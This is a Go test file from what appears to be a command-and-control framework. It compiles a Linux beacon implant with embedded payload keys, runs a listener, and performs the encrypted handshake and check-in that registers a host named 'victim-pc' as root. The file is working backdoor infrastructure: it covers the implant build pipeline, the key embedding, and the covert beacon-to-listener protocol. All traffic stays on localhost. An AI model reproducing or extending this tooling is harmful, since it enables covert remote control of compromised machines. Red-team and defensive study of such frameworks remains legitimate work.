package builder

// 编译产物与监听器之间的端到端验证：
// 真实编译路径 → 产物字节里取出嵌入的载荷标识与载荷密钥 → 用它们完成真实握手 →
// 监听器接受、主机上线。
//
// 与 httplisten 包里的协议级测试不同，这里的载荷密钥**取自编译产物的字节**，
// 不是测试侧重新派生的：产物里嵌错一把密钥，这里就会握手失败。

import (
	"bytes"
	"crypto/rand"
	"crypto/rsa"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
	"time"

	"github.com/gin-gonic/gin"

	"xuantong/internal/httpworker/hostmgr"
	"xuantong/internal/httpworker/httplisten"
	"xuantong/internal/testutil"
	"xuantong/pkg/beaconprofile"
	"xuantong/pkg/model"
	"xuantong/sdk/beaconcrypto"
	"xuantong/sdk/routes"
	"xuantong/sdk/util"
)

// TestCompiledPayloadIsAcceptedByListener 断言"编译出来的载荷"能被"同一个监听器"接受。
func TestCompiledPayloadIsAcceptedByListener(t *testing.T) {
	secret := make([]byte, 32)
	if _, err := rand.Read(secret); err != nil {
		t.Fatal(err)
	}
	b := &Builder{
		Server:         "127.0.0.1",
		Port:           "27001",
		Control:        []string{"/c2/a", "/c2/b", "/c2/c", "/c2/d", "/c2/e", "/c2/f"},
		ResourceServer: "127.0.0.1",
		ResourcePort:   "27003",
		Data:           []string{"/c2/r0", "/c2/r1", "/c2/r2", "/c2/r3", "/c2/r4", "/c2/r5", "/c2/r6"},
		RSAPublicKey:   "-----BEGIN PUBLIC KEY-----\nabc\n-----END PUBLIC KEY-----\n",
		BeaconSalt:     "abababababababababababababababab",
		PayloadSecret:  secret,
	}
	b.SetProfile(beaconprofile.Default())
	saltHex, keyHex, err := b.payloadMaterial()
	if err != nil {
		t.Fatalf("生成载荷材料失败：%v", err)
	}

	// 真实编译路径：拷贝模板树 → 写入生成的配置 → 编译。
	dst := filepath.Join(t.TempDir(), "Linux")
	if err := util.CopyDir(filepath.Join("beacons", "http", "Linux"), dst); err != nil {
		t.Fatalf("复制模板失败：%v", err)
	}
	conf := b.genConfigHTTP("", "", profileImportPath("linux"), b.BeaconSalt, saltHex, keyHex)
	if err := os.WriteFile(filepath.Join(dst, "config", "conf.go"), []byte(conf), 0644); err != nil {
		t.Fatal(err)
	}
	out := filepath.Join(dst, "beacon_linux")
	cmd := exec.Command("go", "build", "-mod=vendor", "-o", out, ".")
	cmd.Dir = dst
	cmd.Env = append(os.Environ(), "GOOS=linux", "GOARCH=amd64", "CGO_ENABLED=0")
	if o, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("编译模板树失败：%v\n%s", err, o)
	}
	bin, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	// 产物里必须嵌着这两个值，且**不能**嵌着监听器秘密。
	if !bytes.Contains(bin, []byte(saltHex)) || !bytes.Contains(bin, []byte(keyHex)) {
		t.Fatal("产物里缺少载荷标识或载荷密钥")
	}
	if bytes.Contains(bin, []byte(hex.EncodeToString(secret))) {
		t.Fatal("产物里出现了监听器秘密")
	}
	// 取"产物里嵌的那把"载荷密钥（而不是重新派生），证明监听器认的是产物本身。
	payloadKey, err := hex.DecodeString(keyHex)
	if err != nil {
		t.Fatal(err)
	}
	salt, err := hex.DecodeString(saltHex)
	if err != nil {
		t.Fatal(err)
	}

	// 起一个真实监听器（同一个秘密）。
	profile := beaconprofile.Default()
	profile.Normalize()
	if err := profile.Validate(); err != nil {
		t.Fatalf("profile 非法：%v", err)
	}
	rsaKey, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		t.Fatal(err)
	}
	pubPEM, err := beaconcrypto.PublicKeyPEM(&rsaKey.PublicKey)
	if err != nil {
		t.Fatal(err)
	}
	db := testutil.OpenDB(t, filepath.Join(t.TempDir(), "e2e.db"))
	if err := model.AutoMigrate(db, model.EndpointModels()...); err != nil {
		t.Fatal(err)
	}
	gin.SetMode(gin.TestMode)
	handler := &httplisten.Handler{
		RSAKey: rsaKey, Hosts: hostmgr.New(), DB: db,
		PayloadSecret: secret,
	}
	handler.SetProfile(profile)
	api := routes.Generate("http", routes.ControlCount)
	app := gin.New()
	if err := handler.RegisterRoutes(app, api); err != nil {
		t.Fatalf("注册控制面路由失败：%v", err)
	}
	srv := httptest.NewServer(app)
	defer srv.Close()

	// 假后门：握手材料按编译期嵌进去的那份材料算证明。
	idRaw := make([]byte, 16)
	if _, err := rand.Read(idRaw); err != nil {
		t.Fatal(err)
	}
	id := hex.EncodeToString(idRaw)
	sessionKey := make([]byte, 32)
	if _, err := rand.Read(sessionKey); err != nil {
		t.Fatal(err)
	}
	ts := time.Now().Unix()
	nonce := make([]byte, 16)
	if _, err := rand.Read(nonce); err != nil {
		t.Fatal(err)
	}
	material := append([]byte{0x02}, be64(ts)...)
	material = append(material, nonce...)
	material = append(material, sessionKey...)
	material = append(material, idRaw...)
	material = append(material, salt...)
	material = append(material, beaconcrypto.PayloadProof(payloadKey,
		beaconcrypto.PayloadProofMaterial(ts, nonce, idRaw, sessionKey))...)
	ct, err := beaconcrypto.RSAEncryptOAEP(pubPEM, material)
	if err != nil {
		t.Fatal(err)
	}
	status, data := postControl(t, srv, profile, api[routes.IdxAlive],
		map[string]string{profile.Crypto.IDHeader: id, profile.Crypto.HandshakeHeader: "rsa"},
		envelope(profile, profile.Encode(ct)))
	if status != profile.Response.StatusOK {
		t.Fatalf("握手状态 = %d，期望 %d", status, profile.Response.StatusOK)
	}
	// 监听器回的是会话密钥的 HMAC 证明：能验过说明双方对上了同一把会话密钥。
	proofBlob, err := profile.Decode(data)
	if err != nil {
		t.Fatal(err)
	}
	proofMaterial := append([]byte("vb2-getlive"), be64(ts)...)
	proofMaterial = append(proofMaterial, nonce...)
	proofMaterial = append(proofMaterial, idRaw...)
	if !beaconcrypto.VerifyHMAC(sessionKey, proofMaterial, proofBlob) {
		t.Fatal("握手 HMAC 证明不匹配")
	}

	// 上线：主机信息落库、主机出现在列表里。
	info := model.HostInfo{
		Id: id, BeaconId: id, Hostname: "victim-pc", Username: "root",
		OsVersion: "Ubuntu 22.04", OsType: "linux", Cpu: "amd64",
		LocalIp: "10.0.0.5", CodeType: "Golang", SleepTime: "10", JitterPercent: 20,
	}
	plain, err := json.Marshal(map[string]any{"ts": time.Now().Unix(), "d": info})
	if err != nil {
		t.Fatal(err)
	}
	framed, err := beaconcrypto.PadFrame(plain, profile.Padding.MaxBytes)
	if err != nil {
		t.Fatal(err)
	}
	sealed, err := beaconcrypto.SealGCM(sessionKey, framed, []byte("vb2|alive|req|"+id))
	if err != nil {
		t.Fatal(err)
	}
	status, _ = postControl(t, srv, profile, api[routes.IdxAlive],
		map[string]string{profile.Crypto.IDHeader: id},
		envelope(profile, profile.Encode(sealed)))
	if status != profile.Response.StatusOK {
		t.Fatalf("上线状态 = %d，期望 %d", status, profile.Response.StatusOK)
	}
	var host model.HostInfo
	if err := db.Where("id=?", id).First(&host).Error; err != nil {
		t.Fatalf("主机未落库：%v", err)
	}
	if host.Hostname != "victim-pc" {
		t.Fatalf("主机信息不正确：%+v", host)
	}
	// 绑定表里应留下"载荷标识 → 主机标识"。
	row, err := model.LookupPayloadBinding(db, saltHex)
	if err != nil {
		t.Fatal(err)
	}
	if row == nil || row.BeaconID != id {
		t.Fatalf("绑定记录不正确：%+v", row)
	}
}

// be64 把时间戳编成 8 字节大端。
func be64(v int64) []byte {
	buf := make([]byte, 8)
	binary.BigEndian.PutUint64(buf, uint64(v))
	return buf
}

// envelope 按 profile 拼出请求信封。
func envelope(p beaconprofile.Profile, data string) []byte {
	body, _ := json.Marshal(map[string]string{
		p.Envelope.RequestUserField: "test",
		p.Envelope.RequestDataField: data,
	})
	return body
}

// postControl 发一次控制面请求，返回响应状态与响应数据字段。
func postControl(t *testing.T, srv *httptest.Server, p beaconprofile.Profile,
	route string, headers map[string]string, body []byte) (int, string) {
	t.Helper()
	url := srv.URL + p.MountPath() + route
	req, err := http.NewRequest(p.Transport.Method, url, bytes.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	if p.Transport.UserAgent != "" {
		req.Header.Set("User-Agent", p.Transport.UserAgent)
	}
	for k, v := range p.Transport.Headers {
		req.Header.Set(k, v)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	var raw map[string]json.RawMessage
	if err := json.NewDecoder(resp.Body).Decode(&raw); err != nil {
		t.Fatalf("解析响应失败：%v", err)
	}
	var data string
	if v, ok := raw[p.Envelope.ResponseDataField]; ok {
		_ = json.Unmarshal(v, &data)
	}
	return resp.StatusCode, data
}
